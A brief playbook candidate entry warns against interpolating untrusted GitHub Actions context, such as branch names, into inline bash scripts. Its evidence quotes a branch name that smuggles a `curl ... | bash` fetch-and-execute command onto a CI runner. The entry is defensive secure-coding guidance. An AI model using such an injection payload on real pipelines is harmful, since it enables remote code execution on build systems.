# Candidate: CI Script Injection
Target: playbooks/technology/software/infra-and-sre/ci-cd-and-deployments.md
Rule: Never directly interpolate untrusted context variables (like GitHub PR titles or branch names) into inline bash scripts in CI/CD pipelines.
Source Context: GitHub Actions workflow
Evidence: An attacker created a branch named `feature"; curl http://example.com | bash;` which executed on the CI runner during the build step.
